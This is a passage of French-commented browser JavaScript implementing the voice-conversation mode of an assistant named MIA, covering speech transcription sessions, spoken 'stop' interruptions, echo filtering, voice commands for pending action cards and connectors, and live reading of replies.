    // s'achève après la fin de la lecture. Sans cette règle, la dernière
    // phrase d'une réponse lue pourrait repartir comme la question suivante :
    // MIA se répondrait à elle-même.
    const itemOrigin = new Map(); // tour → 'speaking' | 'other'
    function originOf(itemId) {
        const now = mode === 'speaking' ? 'speaking' : 'other';
        if (!itemId) return now;
        if (!itemOrigin.has(itemId)) {
            if (itemOrigin.size >= 200) itemOrigin.delete(itemOrigin.keys().next().value);
            itemOrigin.set(itemId, now);
        }
        return itemOrigin.get(itemId);
    }

    const transcriber = createRealtimeTranscriber({
        purpose: 'conversation',
        silenceMessage: t('Conversation vocale : aucun son reçu. Vérifiez que le micro capte du son.'),
        // Pendant la lecture, le micro n'est ouvert que pour un éventuel
        // « stop » : le silence de l'utilisateur y est normal.
        expectsSpeech: () => mode === 'listening',
        // Hors iPhone et iPad, la capture reste ouverte d'un tour à l'autre :
        // reprendre le micro est immédiat. Sur iOS elle est refermée — c'est
        // ce qui rend le haut-parleur et le volume du média (cf. releaseMic).
        keepCapture: () => !IS_IOS,
        onFatal: (message, payload) => showLlmErrorToast(payload, message, t('Conversation vocale impossible')),
        onStarted: () => { startListening(); ensureInterrupter(); },
        onSpeechStart: (itemId) => {
            // On parle par-dessus MIA : sa voix baisse TOUT DE SUITE, sans
            // attendre le texte — c'est lui qui dira s'il fallait se taire.
            if (originOf(itemId) === 'speaking') { startHush(itemId); return; }
            if (mode === 'listening' && !turnText) setLive('…');
        },
        onSpeechStop: (itemId) => { hushSpeechEnded(itemId); },
        onDelta: (delta, itemId) => {
            if (originOf(itemId) === 'speaking' || mode !== 'listening') return;
            turnText += delta;
            setLive(turnText);
        },
        onCompleted: (transcript, itemId) => {
            if (originOf(itemId) === 'speaking') {
                if (mode === 'speaking' && !hearWhileSpeaking(transcript)) hushMissed(itemId);
                return;
            }
            if (mode !== 'listening') return;
            // Le tour est validé par la détection de tour SERVEUR : le texte
            // complet remplace les fragments reçus en cours de route.
            if (transcript) turnText = transcript;
            endTurn();
        },
        onStopped: () => { if (mode !== 'off') endConversation(); },
    });

    // ---- L'oreille de la lecture : une SECONDE session Realtime -----------
    // La session d'écoute laisse finir une phrase (détection sémantique) —
    // c'est ce qu'il faut pour une demande, et ce qui rend un « stop » lent :
    // un ordre court « n'a pas l'air fini », son texte n'arrive que plusieurs
    // secondes après le mot, et OpenAI ignore un passage à la détection au
    // silence en cours de session. Pendant que MIA lit, le micro part donc
    // vers une AUTRE session, ouverte dès sa création avec un silence court
    // (purpose=interruption, cf. ChatController::interruptionSessionCandidates) :
    // « stop » y est rendu en moins d'une seconde.
    //  - Ce qu'elle entend PENDANT la lecture : un ordre d'arrêt, ou rien.
    //    Jamais un message. Une fois l'ordre entendu, ce qui est dit dans la
    //    foulée est le tour suivant (cf. « La suite d'un stop »).
    //  - Le micro ne part que vers UNE session à la fois : les minutes
    //    écoutées sont celles d'une seule session.
    //  - Ouverte en arrière-plan, sans micro, dès que la conversation démarre
    //    (interruption à la voix allumée). Ses pannes ne se voient pas : la
    //    session d'écoute prend alors le relais, détection raccourcie
    //    (cf. openBargeMic) — le comportement d'avant cette seconde session.
    const INTERRUPTER_TRIES_MAX = 3;
    const interrupter = createRealtimeTranscriber({
        purpose: 'interruption',
        background: true,           // ni toast, ni fenêtre de quota : la session d'écoute les porte
        expectsSpeech: () => false, // le silence y est la règle
        keepCapture: () => !IS_IOS,
        onFatal: () => {},
        // Établie trop tard (conversation finie, réglage éteint entre-temps) : refermée.
        onStarted: () => { if (mode === 'off' || !bargeIn) interrupter.stop(); },
        onSpeechStart: (itemId) => {
            earBusy.set(itemId, ++earOrder);
            if (suite) { suiteSpeech(suite); return; }
            if (bargeEar === interrupter) startHush('ear:' + itemId);
        },
        onSpeechStop: (itemId) => { hushSpeechEnded('ear:' + itemId); },
        onCompleted: (transcript, itemId) => {
            const order = earBusy.get(itemId) || ++earOrder; // tour sans début signalé : le dernier arrivé
            earBusy.delete(itemId);
            if (suite) { suiteHeard(suite, transcript, order); return; }
            // Phrase achevée après la fin de la lecture : ni ordre, ni message.
            if (mode !== 'speaking' || bargeEar !== interrupter) return;
            if (!hearWhileSpeaking(transcript, order)) hushMissed('ear:' + itemId);
        },
        // Perdue : en pleine lecture, la session d'écoute reprend le micro ;
        // en pleine suite, celle-ci part avec ce qui est déjà transcrit.
        onStopped: () => {
            earBusy.clear();
            if (suite) armSuite(suite, 0);
            if (bargeEar !== interrupter) return;
            bargeEar = null;
            bargeMicOpen = false;
            endHush(true);
            syncBargeMic();
        },
    });

    /** Ouvre l'oreille de la lecture, sans micro, si l'interruption à la voix est allumée. */
    function ensureInterrupter() {
        if (!bargeIn || mode === 'off') return;
        if (interrupter.isRecording() || interrupter.isConnecting()) return;
        if (interrupterTries >= INTERRUPTER_TRIES_MAX) return; // refusée à répétition : on n'insiste pas
        interrupterTries++;
        interrupter.releaseMic(); // ouverte SANS micro : il n'y part qu'à la lecture
        Promise.resolve(interrupter.start()).catch(() => {});
    }
    function stopInterrupter() {
        if (bargeEar === interrupter) bargeEar = null;
        interrupter.stop();
    }

    // Micro de la lecture : vers l'oreille dédiée si elle est établie, sinon
    // vers la session d'écoute, dont la détection de tour est raccourcie le
    // temps de la lecture (elle reste du même type : « stop » y est plus lent).
    // Rend la prise du micro (promesse).
    function openBargeMic() {
        bargeMicOpen = true;
        earBusy.clear(); // une lecture neuve : rien n'y est encore dit
        const ear = bargeEar = interrupter.isRecording() ? interrupter : transcriber;
        if (ear === transcriber) {
            transcriber.setTurnDetection?.('fast');
            ensureInterrupter(); // pour la lecture suivante
        }
        return ear.attachMic();
    }
    function closeBargeMic() {
        if (!bargeMicOpen) return;
        bargeMicOpen = false;
        const ear = bargeEar || transcriber;
        bargeEar = null;
        ear.releaseMic();
    }

    // ---- La suite d'un stop ------------------------------------------------
    // « Stop, et pour demain ? » : le silence court de l'oreille coupe à la
    // virgule — « Stop. » arrive seul, « Et pour demain ? » un instant plus
    // tard, dans un autre tour (constaté contre l'API). MIA se tait à l'ordre ;
    // le micro reste ensuite sur l'oreille le temps de savoir si l'on enchaîne :
    //  - rien ne se dit dans SUITE_GRACE_MS : écoute ordinaire (repère, micro
    //    rendu à la session d'écoute) ;
    //  - on enchaîne : les tours qui suivent sont recollés jusqu'à un silence
    //    de SUITE_GAP_MS, puis partent comme le tour suivant (routeTurn : un
    //    message, ou un ordre pour une carte). Rien n'est perdu entre deux
    //    sessions, et rien n'est envoyé coupé en deux.
    // Un tour commencé AVANT l'ordre n'est jamais repris (règle de toujours :
    // une phrase commencée pendant la lecture n'est pas un message). Un tour
    // commencé après l'ordre mais avant que MIA se taise peut être sa voix,
    // revenue par le micro : il est comparé au texte qu'elle lisait.
    function beginSuite(first, spoken, stopOrder) {
        const seq = newTurn();
        // `duringReading` : rangs des tours déjà commencés, donc dits avant que MIA se taise.
        const s = suite = { seq, parts: first ? [first] : [], spoken, stopOrder, duringReading: new Set(earBusy.values()), timer: null, deadline: null };
        s.deadline = setTimeout(() => endSuite(s), SUITE_MAX_MS);
        setMode('listening', t('Je vous écoute'));
        setLive(first || '');
        if (!suitePending(s)) armSuite(s, SUITE_GRACE_MS);
    }
    /** Un tour de la suite est-il encore en train d'être dit, ou transcrit ? */
    function suitePending(s) {
        for (const order of earBusy.values()) if (order > s.stopOrder) return true;
        return false;
    }
    function armSuite(s, ms) {
        clearTimeout(s.timer);
        s.timer = setTimeout(() => { if (suite === s && !suitePending(s)) endSuite(s); }, ms);
    }
    // On enchaîne : la suite attend la fin de ce qui se dit.
    function suiteSpeech(s) {
        clearTimeout(s.timer);
        s.timer = null;
        if (!s.parts.length) setLive('…');
    }
    function suiteHeard(s, transcript, order) {
        const said = String(transcript || '').replace(/\s+/g, ' ').trim();
        const beforeOrder = order < s.stopOrder; // commencé avant « stop » : jamais un message
        // Commencé avant que MIA se taise : ce peut être sa voix, revenue par le micro.
        const echo = s.duringReading.has(order) && !!VC && VC.looksLikeEcho(said, s.spoken);
        if (said && !beforeOrder && !echo) {
            s.parts.push(said);
            setLive(s.parts.join(' '));
        }
        if (!suitePending(s)) armSuite(s, SUITE_GAP_MS);
    }
    function endSuite(s) {
        if (suite !== s) return;
        cancelSuite();
        if (mode !== 'listening' || s.seq !== turnSeq) {
            // La conversation a bougé entre-temps : rien ne part, et le micro
            // de la lecture n'est jamais laissé ouvert derrière soi.
            if (mode !== 'speaking') closeBargeMic();
            return;
        }
        const text = s.parts.join(' ').replace(/\s+/g, ' ').trim();
        if (text) {
            closeBargeMic();
            if (routeTurn(text)) return;
        }
        startListening();
    }
    function cancelSuite() {
        const s = suite;
        if (!s) return;
        suite = null;
        clearTimeout(s.timer);
        clearTimeout(s.deadline);
    }

    /** Remet à zéro ce qui appartient à UN tour ; rend son numéro. */
    function newTurn() {
        endHush(false); // la voix ne reste jamais baissée d'un tour sur l'autre
        turnText = '';
        speakAbort?.abort();
        speakAbort = null;
        stopTicks();
        announced = new Set();
        turnOutcome = null;
        readerDone  = true;
        readerSpoke = false;
        liveWaiting = false;
        return ++turnSeq;
    }

    // Nouveau tour d'écoute : le repère « je vous écoute » joue d'abord, le
    // micro n'est repris qu'ensuite — un son joué micro ouvert repasserait
    // dans la transcription. Un micro resté ouvert pendant la lecture
    // (interruption à la voix) est donc relâché AVANT le repère.
    async function startListening() {
        if (mode === 'off') return;
        cancelSuite();
        closeBargeMic();
        const seq = newTurn();
        setMode('listening', t('Je vous écoute'));
        setLive(''); // l'invite « dites stop » de la lecture ne vaut plus : place à la transcription
        prefetchCardCues();
        await enqueueAudio(earcon('listen'), () => mode === 'listening' && seq === turnSeq);
        if (mode !== 'listening' || seq !== turnSeq) return;
        // Pour une demande, la détection de fin de tour de la session (elle
        // laisse finir une phrase) ; la courte ne vaut que pendant la lecture.
        transcriber.setTurnDetection?.('base');
        transcriber.attachMic();
        paintSources();
    }

    // Fin de tour : la phrase est d'abord ROUTÉE — ce qui a été dit n'est pas
    // toujours un message. Rien de reconnu (ordre d'arrêt dit alors que MIA
    // ne lit plus) : on continue d'écouter, sans rien envoyer.
    function endTurn() {
        const text = turnText.replace(/\s+/g, ' ').trim();
        turnText = '';
        if (!text) { setLive(''); return; } // faux tour (bruit) : on continue d'écouter
        if (!routeTurn(text)) setLive('');
    }

    /**
     * Décide de ce qu'une phrase DÉCLENCHE, dans cet ordre :
     *  1. un ordre pour la carte en attente (« approuve », « envoie-le ») ;
     *  2. un connecteur à allumer ou éteindre (« active Gmail ») ;
     *  3. la fin de la conversation (« au revoir ») ;
     *  4. un ordre d'arrêt seul, alors que rien n'est lu : ni action, ni
     *     message — « stop » n'a rien à dire à l'assistant (rend false) ;
     *  5. sinon, un message ordinaire.
     */
    function routeTurn(text) {
        if (VC) {
            const order = cardOrder(text);
            if (order) { actOnCard(order.card, order.cmd); return true; }
            const sw = VC.connectorCommand ? VC.connectorCommand(text) : null;
            if (sw) { switchConnectors(sw); return true; }
            if (VC.endCommand(text)) { farewell(); return true; }
            const stop = VC.stopCommand(text);
            if (stop && stop.hard && !stop.remainder) return false;
        }
        sendTurn(text);
        return true;
    }

    // Message ordinaire : le micro est RELÂCHÉ avant l'envoi (la réponse lue
    // ne doit pas repasser dans le micro, et iOS ne rend le haut-parleur
    // qu'une fois la capture fermée), le repère « envoyé » confirme que la
    // demande est partie, puis la transcription part par submitForm —
    // création de la conversation, pièces jointes, outil engagé, bases
    // cochées : rien n'est recopié.
    async function sendTurn(text) {
        transcriber.releaseMic();
        setMode('sending', t('Envoi…'));
        const seq = turnSeq;
        enqueueAudio(earcon('sent'), () => (mode === 'sending' || mode === 'thinking') && seq === turnSeq);
        await previousReplySettled();
        if (mode !== 'sending' || seq !== turnSeq) return;
        msgInput.value = text;
        msgInput.dispatchEvent(new Event('input', { bubbles: true }));
        submitTurn();
    }

    // Une réponse interrompue en pleine écriture (« stop », Passer) met un
    // instant à s'arrêter côté serveur : la question suivante attend qu'elle
    // soit close — deux réponses ne s'écrivent jamais en même temps dans la
    // même conversation. Au-delà de quinze secondes, on n'attend plus.
    function previousReplySettled() {
        const deadline = Date.now() + 15000;
        return new Promise((resolve) => {
            const check = () => {
                if (!turnStream || turnStream.done || Date.now() > deadline) { resolve(); return; }
                setTimeout(check, 150);
            };
            check();
        });
    }

    // ---- Ordres pour la carte en attente ---------------------------------
    // La carte visée est la plus récente encore en attente dans le fil
    // affiché. La décision (voice-commands.js) ne voit que la phrase et ce
    // que la carte dit d'elle-même : jamais le contenu d'un email ni d'un
    // document — rien de ce qu'un tiers a écrit ne peut « approuver ».
    function cardOrder(text) {
        const cards = pendingActionCards();
        if (!cards.length) return null;
        const card = cards[cards.length - 1];
        const cmd = VC.cardCommand(text, voiceCardContext(card));
        return cmd ? { card, cmd } : null;
    }

    // Annonce parlée d'une issue (phrase courte, en cache comme les annonces
    // d'actions) : elle attend son tour dans la file, et se tait si la
    // conversation est passée à autre chose.
    async function sayCue(type, alive) {
        const url = await cueUrl(type);
        if (url && alive()) await enqueueAudio(url, alive, voiceRate);
    }

    // Annonces probables pour la carte en attente, chargées à l'avance : la
    // réponse à « envoie » ne doit pas attendre une synthèse.
    function prefetchCardCues() {
        if (!VC) return;
        const cards = pendingActionCards();
        if (!cards.length) return;
        const isMail = cards[cards.length - 1].classList.contains('mail-draft-card');
        (isMail
            ? ['vc_send_confirm', 'vc_sent', 'vc_draft', 'vc_improving', 'vc_improved', 'vc_cancelled']
            : ['vc_done', 'vc_cancelled', 'vc_say_approve']
        ).forEach((type) => { cueUrl(type); });
    }

    // L'ordre s'exécute par le code du CLIC (runVoiceCardCommand) ; les deux
    // notes « envoyé » accusent réception tout de suite, puis MIA dit l'issue
    // — « Email envoyé », « C'est annulé », « L'envoi est définitif… » — et
    // écoute de nouveau.
    async function actOnCard(card, cmd) {
        transcriber.releaseMic();
        const seq = turnSeq;
        const alive = () => mode === 'acting' && seq === turnSeq;
        setMode('acting', t('Je m\'en occupe…'));
        enqueueAudio(earcon('sent'), alive);
        let cues = [];
        try {
            cues = cmd.act === 'read'
                ? await readCardAloud(card, alive)
                : await runVoiceCardCommand(card, cmd, (type) => { sayCue(type, alive); });
        } catch (e) {
            console.error('[voice] card command failed', e);
            cues = ['vc_failed'];
        }
        for (const type of cues) {
            if (!alive()) return;
            await sayCue(type, alive);
        }
        if (alive()) startListening();
    }

    // « Lis-le » : MIA lit la carte en attente — pour un email, à qui il part,
    // son objet, son texte. Le serveur relit la carte EN BASE (jamais un texte
    // envoyé d'ici) et en rend l'audio. Passer, Espace, Échap ou un toucher
    // sur le bandeau coupent la lecture ; MIA écoute ensuite la décision.
    async function readCardAloud(card, alive) {
        const id = card && card.dataset ? String(card.dataset.actionId || '') : '';
        if (!id) return ['vc_failed'];
        if (barStatus) barStatus.textContent = t('Je vous la lis…');
        const fd = new FormData();
        fd.append('action_id', id);
        const r = await fetchWithSessionGuard(`/chat/${convId()}/voice/card`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        if (r.status === 204) return ['vc_failed']; // carte tranchée entre-temps, ou rien à lire
        if (!r.ok) {
            const err = await r.json().catch(() => ({}));
            if (r.status === 429 && handleQuotaExceededPayload(err)) { endConversation(); return []; }
            return ['vc_failed'];
        }
        const url = URL.createObjectURL(await r.blob());
        if (!alive()) { URL.revokeObjectURL(url); return []; }
        cardReading = true;
        if (barSkip) barSkip.hidden = false;
        try {
            await enqueueAudio(url, alive, voiceRate);
        } finally {
            cardReading = false;
            if (barSkip && mode !== 'speaking') barSkip.hidden = true;
            URL.revokeObjectURL(url);
        }
        return [];
    }

    // ---- Connecteurs ------------------------------------------------------
    // En conversation vocale, personne n'ouvre le menu « + » : les connecteurs
    // reliés s'activent À LA DEMANDE (submitForm envoie « Laisser MIA
    // choisir » dès que l'administrateur le propose — le serveur reste juge),
    // et l'on peut en allumer ou en éteindre un à la voix (« active Gmail »).
    // Le bandeau dit lesquels servent : sans cette ligne, impossible de savoir
    // à l'oreille si MIA a accès aux mails ou à l'agenda.
    function connectorRowsNow() {
        return Array.from(document.querySelectorAll('#plusMenuFoldBody .plus-menu-row[data-connector]'))
            .filter((row) => row.dataset.connector !== 'auto' && row.dataset.disabled !== '1');
    }
    function rowToggle(row) { return row.querySelector('input[type="checkbox"]'); }
    function rowName(row) { return String(row.dataset.service || row.dataset.label || '').trim(); }
    function modelUsesTools() {
        const select = document.getElementById('llmSelect');
        return !!(window.LLM_INFO && select && window.LLM_INFO[select.value] && window.LLM_INFO[select.value].tool_use);
    }
    function paintSources() {
        if (!barSources) return;
        const rows = connectorRowsNow();
        const on   = rows.filter((row) => rowToggle(row)?.checked);
        const auto = !!document.getElementById('connectorsAutoToggle');
        let text = '';
        if (rows.length > 0 && !modelUsesTools()) {
            text = t('Connecteurs indisponibles avec ce modèle');
        } else if (on.length > 0) {
            text = t('Connecteurs : {liste}', { liste: on.map(rowName).join(', ') })
                + (auto && on.length < rows.length ? ' · ' + t('les autres à la demande') : '');
        } else if (rows.length > 0) {
            text = auto
                ? t('Connecteurs à la demande : {liste}', { liste: rows.map(rowName).join(', ') })
                : t('Connecteurs éteints — dites « active » suivi de leur nom');
        }
        barSources.textContent = text;
        barSources.hidden = text === '' || mode === 'off';
    }
    // Un interrupteur du menu « + » touché pendant la conversation : la ligne suit.
    document.addEventListener('change', () => { if (mode !== 'off') paintSources(); });

    // Allume ou éteint ce que l'ordre désigne ; rend l'annonce à dire. Le
    // geste passe par l'interrupteur du menu « + » (même mémoire, mêmes
    // indicateurs qu'un clic). Un service non relié ne s'allume pas d'ici.
    function applyConnectorCommand(cmd) {
        const rows = connectorRowsNow();
        const byKey = new Map(rows.map((row) => [row.dataset.connector, row]));
        const webToggle = document.getElementById('webAccessToggle');
        const boxes = [];
        if (cmd.all) {
            rows.forEach((row) => boxes.push(rowToggle(row)));
        } else {
            (cmd.targets || []).forEach((keys) => {
                if (keys.includes('web')) { if (webToggle) boxes.push(webToggle); return; }
                const key = keys.find((k) => byKey.has(k));
                if (key) boxes.push(rowToggle(byKey.get(key)));
            });
        }
        const usable = boxes.filter((box) => box && !box.disabled);
        if (!usable.length) return 'vc_connector_unlinked';
        // Allumer un connecteur sur un modèle sans outils ouvrirait la fenêtre
        // de choix du modèle : à la voix, on le dit simplement.
        if (cmd.on && usable.some((box) => box !== webToggle) && !modelUsesTools()) return 'vc_connector_model';
        usable.forEach((box) => {
            if (box.checked === cmd.on) return;
            box.checked = cmd.on;
            box.dispatchEvent(new Event('change', { bubbles: true }));
        });
        paintSources();
        return cmd.on ? 'vc_connector_on' : 'vc_connector_off';
    }

    async function switchConnectors(cmd) {
        transcriber.releaseMic();
        const seq = turnSeq;
        const alive = () => mode === 'acting' && seq === turnSeq;
        setMode('acting', t('Je m\'en occupe…'));
        enqueueAudio(earcon('sent'), alive);
        let cue = 'vc_failed';
        try { cue = applyConnectorCommand(cmd); } catch (e) { console.error('[voice] connector command failed', e); }
        await sayCue(cue, alive);
        if (alive()) startListening();
    }

    // « Au revoir » : MIA salue, puis la conversation se termine.
    async function farewell() {
        transcriber.releaseMic();
        const seq = turnSeq;
        const alive = () => mode === 'acting' && seq === turnSeq;
        setMode('acting', t('À bientôt'));
        await sayCue('vc_bye', alive);
        if (alive()) endConversation();
    }

    // ---- Interruption à la voix ------------------------------------------
    /** Texte de la réponse en cours de lecture (référence pour reconnaître un écho). */
    function spokenText() {
        return (turnStream && turnStream.rawText) || '';
    }

    // Micro ouvert ou non pendant la lecture, selon le réglage DU MOMENT.
    function syncBargeMic() {
        if (mode !== 'speaking') return;
        if (bargeIn && !bargeMicOpen) {
            openBargeMic();
            setLive(t('Dites « stop » pour l\'interrompre'));
        } else if (!bargeIn && bargeMicOpen) {
            endHush(true);
            closeBargeMic();
            setLive('');
        }
    }

    // Une phrase entendue PENDANT la lecture. Seul un ordre d'arrêt compte ;
    // tout le reste est ignoré — une remarque, un « oui » d'approbation, ou
    // la voix de MIA elle-même, revenue par le micro (MiaVoiceCommands.
    // interruption compare la phrase au texte en cours de lecture). Un ordre
    // suivi d'autre chose (« stop, et pour demain ? ») emporte la suite.
    // `earRank` : rang du tour dans l'oreille de la lecture, quand c'est elle
    // qui l'a entendu (cf. « La suite d'un stop ») ; absent pour la session d'écoute.
    function hearWhileSpeaking(transcript, earRank) {
        const said = String(transcript || '').replace(/\s+/g, ' ').trim();
        if (!said || !VC) return false;
        const hit = VC.interruption(said, spokenText());
        if (hit) interruptSpeech(hit.remainder, earRank);
        return !!hit; // faux : ce n'était pas un ordre d'arrêt, la voix reprend (cf. hushMissed)
    }

    // ---- Voix baissée dès que l'on parle ---------------------------------
    // Le texte d'un « stop » n'arrive qu'une fois le tour clos et transcrit :
    // une à deux secondes pendant lesquelles MIA continuait à pleine voix,
    // par-dessus celui qui voulait la couper. Dès que la détection de parole
    // du serveur signale une voix PENDANT la lecture, la sienne baisse (ou se
    // met en pause là où le volume ne se règle pas) ; si l'on parle encore
    // HUSH_PAUSE_MS plus tard, elle se tait tout à fait. Le texte tranche
    // ensuite : un ordre d'arrêt la coupe (interruptSpeech), tout le reste —
    // une remarque, une toux, sa propre voix revenue par le micro — lui rend
    // la parole là où elle s'était arrêtée.
    // Un appareil dont le micro entend trop MIA la ferait hoqueter à chaque
    // phrase : après HUSH_MISSES_MAX fausses alertes, la voix ne baisse plus
    // de la conversation. « Stop » marche toujours, comme avant.
    function startHush(itemId) {
        if (hush || !bargeIn || mode !== 'speaking' || hushMisses >= HUSH_MISSES_MAX) return;
        const h = hush = { itemId, volume: player.volume, paused: false, pauseTimer: null, endTimer: null };
        const pause = () => {
            if (hush !== h || player.paused || player.ended || !player.src) return;
            try { player.pause(); h.paused = true; } catch (_) {}
        };
        if (canDuck) {
            try { player.volume = h.volume * HUSH_LEVEL; } catch (_) {}
            h.pauseTimer = setTimeout(pause, HUSH_PAUSE_MS);
        } else {
            pause();
        }
        h.endTimer = setTimeout(() => { if (hush === h) endHush(true); }, HUSH_MAX_MS);
        bar?.classList.add('is-hushed');
    }
    // On s'est tu : le texte ne devrait plus tarder. S'il ne vient pas, la voix reprend.
    function hushSpeechEnded(itemId) {
        const h = hush;
        if (!h || h.itemId !== itemId) return;
        clearTimeout(h.endTimer);
        h.endTimer = setTimeout(() => { if (hush === h) endHush(true); }, HUSH_VERDICT_MS);
    }
    // Ce qui a été dit n'était pas un ordre d'arrêt : fausse alerte.
    function hushMissed(itemId) {
        if (!hush || hush.itemId !== itemId) return;
        hushMisses++;
        endHush(true);
    }
    /** Rend son volume à la voix ; `resume` : elle reprend si elle avait été mise en pause. */
    function endHush(resume) {
        const h = hush;
        if (!h) return;
        hush = null;
        clearTimeout(h.pauseTimer);
        clearTimeout(h.endTimer);
        try { player.volume = h.volume; } catch (_) {}
        bar?.classList.remove('is-hushed');
        if (resume && h.paused && mode === 'speaking' && player.src && player.paused) {
            try {
                const p = player.play();
                if (p && typeof p.catch === 'function') p.catch(() => {});
            } catch (_) {}
        }
    }

    // « Stop » (ou Passer) : MIA se tait et vous écoute. Si sa réponse
    // s'écrit encore, l'écriture s'arrête aussi (cf. stopWriting).
    function interruptSpeech(remainder, earRank) {
        if (mode !== 'speaking') return;
        hushMisses = 0; // un vrai « stop » : la baisse de la voix a servi
        const spoken = spokenText();
        stopReading();
        stopWriting();
        // Entendu par l'oreille de la lecture : ce qui est dit dans la foulée
        // arrive en tours séparés — on les attend avant de rendre l'écoute.
        if (earRank && bargeEar === interrupter) {
            beginSuite(remainder, spoken, earRank);
            return;
        }
        if (remainder) {
            // L'ordre portait déjà la suite : elle part comme le tour suivant,
            // sans repasser par l'écoute.
            closeBargeMic();
            newTurn();
            if (routeTurn(remainder)) return;
        }
        startListening();
    }

    function skipSpeech() { interruptSpeech(''); }

    // ---- Interrompre sans la voix ----------------------------------------
    // Passer, la barre d'espace, Échap, un toucher sur le bandeau, le bouton
    // du casque : le même geste, immédiat — là où la voix demande le temps
    // d'une transcription, et sur iPhone où l'interruption à la voix est
    // éteinte par défaut. Coupe la lecture d'une réponse, ou celle d'une
    // carte (« lis-le ») ; hors lecture, ne fait rien.
    function interruptNow() {
        if (mode === 'speaking') { skipSpeech(); return true; }
        if (mode === 'acting' && cardReading) { stopPlayer(); return true; }
        return false;
    }
    function canInterruptNow() {
        return mode === 'speaking' || (mode === 'acting' && cardReading);
    }
    // Espace n'est confisqué que là où il ne sert à rien d'autre : jamais
    // dans un champ où l'on écrit, ni sur un bouton ou un lien (il les
    // actionne) — sauf le bouton de la conversation, que la souris vient de
    // quitter et où Espace TERMINERAIT la conversation au lieu de couper MIA.
    function spaceIsFree(target) {
        if (!target || target === document.body || target === btn) return true;
        if (target === msgInput) return msgInput.value === '';
        if (target.isContentEditable) return false;
        return !/^(INPUT|TEXTAREA|SELECT|BUTTON|A|SUMMARY)$/.test(String(target.tagName || ''));
    }
    let spaceTaken = false; // le relâchement de la touche ne doit pas « cliquer » le bouton
    document.addEventListener('keydown', (ev) => {
        if (!canInterruptNow() || ev.defaultPrevented || ev.ctrlKey || ev.metaKey || ev.altKey) return;
        const space = ev.key === ' ' || ev.code === 'Space';
        if (ev.key !== 'Escape' && !space) return;
        if (space && !spaceIsFree(ev.target)) return;
        ev.preventDefault();
        spaceTaken = space;
        interruptNow();
    });
    document.addEventListener('keyup', (ev) => {
        if (!spaceTaken || !(ev.key === ' ' || ev.code === 'Space')) return;
        spaceTaken = false;
        ev.preventDefault();
    });
    // Le bandeau entier, hors de ses commandes.
    bar?.addEventListener('click', (ev) => {
        const target = ev && ev.target;
        if (target && typeof target.closest === 'function' && target.closest('button, select, input, label')) return;
        interruptNow();
    });
    // Bouton du casque, touches média du clavier, écran verrouillé : pause,
    // stop et « suivant » interrompent ; « lecture » ne relance jamais un son
    // que l'on vient de couper.
    let mediaKeysBound = false;
    function bindMediaKeys(on) {
        if (on === mediaKeysBound) return;
        const session = navigator.mediaSession;
        if (!session || typeof session.setActionHandler !== 'function') return;
        mediaKeysBound = on;
        const set = (action, handler) => { try { session.setActionHandler(action, handler); } catch (_) {} };
        ['pause', 'stop', 'nexttrack'].forEach((action) => set(action, on ? () => { interruptNow(); } : null));
        set('play', on ? () => {} : null);
    }

    // Interrompre MIA pendant qu'elle écrit encore arrête aussi l'écriture —
    // même demande que le bouton Stop du chat : on ne se tait pas en
    // continuant d'écrire, et la question suivante ne doit pas attendre la fin
    // d'une réponse que l'on a coupée. Le texte déjà écrit reste dans le fil,
    // marqué « réponse interrompue ».
    function stopWriting() {
        const st = turnStream;
        if (!st || st.done || !turnJobId || String(st.jobId) !== turnJobId) return;
        // Même arrêt que le bouton Stop (le texte s'arrête tout de suite à
        // l'écran, la réponse enregistrée est celle qui était écrite).
        if (typeof window.miaStopJob === 'function') { window.miaStopJob(turnJobId); return; }
        st.aborted = true;
        fetch(`/jobs/${turnJobId}/cancel`, { method: 'POST', headers: { 'X-CSRF-Token': csrfToken } }).catch(() => {});
    }

    // ---- Lecture en direct -------------------------------------------------
    // La voix démarre dès la première phrase écrite, sans attendre la fin de
    // la réponse. Le serveur relit ce que la génération du tour a déjà
    // produit — jamais un texte envoyé par le navigateur — et en rend le
    // passage suivant, coupé à une fin de phrase (POST /jobs/{id}/speak).
    // « Pas encore » (202) : la phrase suivante s'écrit ; on attend un nouveau
    // fragment du flux (mia:chat-progress), puis on redemande. Un seul passage
    // d'avance pendant qu'un autre joue, chacun au plus LIVE_GROWTH fois le
    // précédent : sa synthèse finit avant la voix qu'il suit, sans blanc.
    const LIVE_GROWTH   = 2.5;
    const LIVE_RETRY_MS = 350;  // jamais deux demandes « pas encore » plus rapprochées
    const LIVE_POLL_MS  = 1500; // sans nouvelle du flux, on redemande quand même
    let progressTick = 0;       // fragments reçus : une demande sait s'il est arrivé du neuf pendant qu'elle partait
    let wakeReader   = () => {};

    /** Un évènement de chat concerne-t-il la réponse du tour ? (fil ET génération) */
    function isTurnEvent(d) {
        if (String(d.convId) !== String(turnConvId)) return false;
        return !d.jobId || !turnJobId || String(d.jobId) === turnJobId;
    }

    document.addEventListener('mia:chat-progress', (ev) => {
        if (!isTurnEvent(ev.detail || {})) return;
        progressTick++;
        wakeReader();
    });

    async function submitTurn() {
        let outcome = false;
        try { outcome = await submitForm(); } catch (e) { console.error('[voice] submit failed', e); }
        if (mode !== 'sending') return; // conversation terminée entre-temps
        if (outcome === true) {
            turnConvId  = String(convId());
            turnStream  = activeStreams.get(turnConvId) || null;
            turnJobId   = turnStream && turnStream.jobId ? String(turnStream.jobId) : null;
            turnOutcome = null;
            setMode('thinking', t('MIA réfléchit…'));
            startTicks();
            if (turnJobId) readReply(turnJobId);
            return;
        }
        if (outcome === 'tool') { startListening(); return; } // création par un outil : rien à lire
        // Envoi refusé (erreur affichée dans le fil, quota, session) : on s'arrête.
        endConversation();
    }

    // Fin de la réponse du tour. Complète : la lecture va jusqu'au bout, puis
    // MIA écoute. Arrêtée (bouton Stop du chat) : MIA se tait et écoute.
    // Autre issue (quota, erreur, suivi perdu) : si MIA n'avait encore rien
    // dit, la conversation s'arrête et dit pourquoi ; sinon, elle finit de
    // lire ce qui a été écrit.
    document.addEventListener('mia:chat-turn-ended', (ev) => {
        const d = ev.detail || {};
        if ((mode !== 'thinking' && mode !== 'speaking') || !isTurnEvent(d)) return;
        turnOutcome = d;
        progressTick++;
        wakeReader(); // la fin du texte peut compléter le dernier passage
        const complete = d.status === 'done' && !d.hadError;
        if (d.status === 'cancelled' || (!complete && !readerSpoke)) stopReading();
        afterReply();
    });

    // La lecture est finie, ou n'avait rien à lire : MIA rend la parole —
    // sauf si la réponse a échoué avant qu'un mot ait été dit.
    function afterReply() {
        if (!readerDone || (mode !== 'thinking' && mode !== 'speaking')) return;
